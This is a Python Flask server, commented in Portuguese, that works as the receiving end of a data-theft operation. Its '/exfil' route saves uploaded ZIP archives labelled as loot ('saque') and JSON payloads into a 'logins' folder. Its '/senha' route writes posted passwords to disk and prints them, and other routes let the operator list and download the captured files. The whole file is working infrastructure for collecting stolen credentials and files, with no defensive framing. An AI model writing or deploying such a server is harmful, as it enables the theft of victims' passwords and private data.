# server.py - Servidor do Render (com suporte a ZIP e JSON)
from flask import Flask, request, jsonify, send_file
import os
import json
from datetime import datetime

app = Flask(__name__)

# Cria a pasta de logs
if not os.path.exists("logins"):
    os.makedirs("logins")

@app.route('/exfil', methods=['POST'])
def receber_dados():
    """Recebe arquivos ZIP ou JSON"""
    print(f"[+] Headers: {request.headers}")
    
    # Caso 1: Recebeu um arquivo (multipart)
    if 'file' in request.files:
        arquivo = request.files['file']
        nome = f"saque_{datetime.now().strftime('%Y%m%d_%H%M%S')}.zip"
        caminho = os.path.join("logins", nome)
        arquivo.save(caminho)
        print(f"[+] ZIP recebido: {nome} ({os.path.getsize(caminho)} bytes)")
        return "OK", 200
    
    # Caso 2: Recebeu JSON
    if request.is_json:
        dados = request.get_json()
        nome = f"json_{datetime.now().strftime('%Y%m%d_%H%M%S')}.json"
        caminho = os.path.join("logins", nome)
        with open(caminho, 'w') as f:
            json.dump(dados, f, indent=2)
        print(f"[+] JSON recebido: {nome}")
        return "OK", 200
    
    return "Formato não suportado", 400

@app.route('/senha', methods=['POST'])
def receber_senha():
    dados = request.get_data(as_text=True)
    nome = f"senha_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"
    with open(os.path.join("logins", nome), 'w') as f:
        f.write(dados)
    print(f"[+] Senha recebida: {dados}")
    return "OK", 200

@app.route('/logs', methods=['GET'])
def listar_logs():
    """Lista todos os arquivos capturados"""
    try:
        arquivos = os.listdir("logins")
        return jsonify({"arquivos": arquivos, "total": len(arquivos)})
    except:
        return jsonify({"erro": "Pasta logins não encontrada"}), 404

@app.route('/download/<nome>', methods=['GET'])
def baixar_arquivo(nome):
    """Baixa um arquivo específico"""
    caminho = os.path.join("logins", nome)
    if os.path.exists(caminho):
        return send_file(caminho, as_attachment=True)
    return "Arquivo não encontrado", 404

@app.route('/', methods=['GET'])
def status():
    return jsonify({
        "status": "servidor ativo",
        "logins": len(os.listdir("logins")) if os.path.exists("logins") else 0
    })

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=10000)
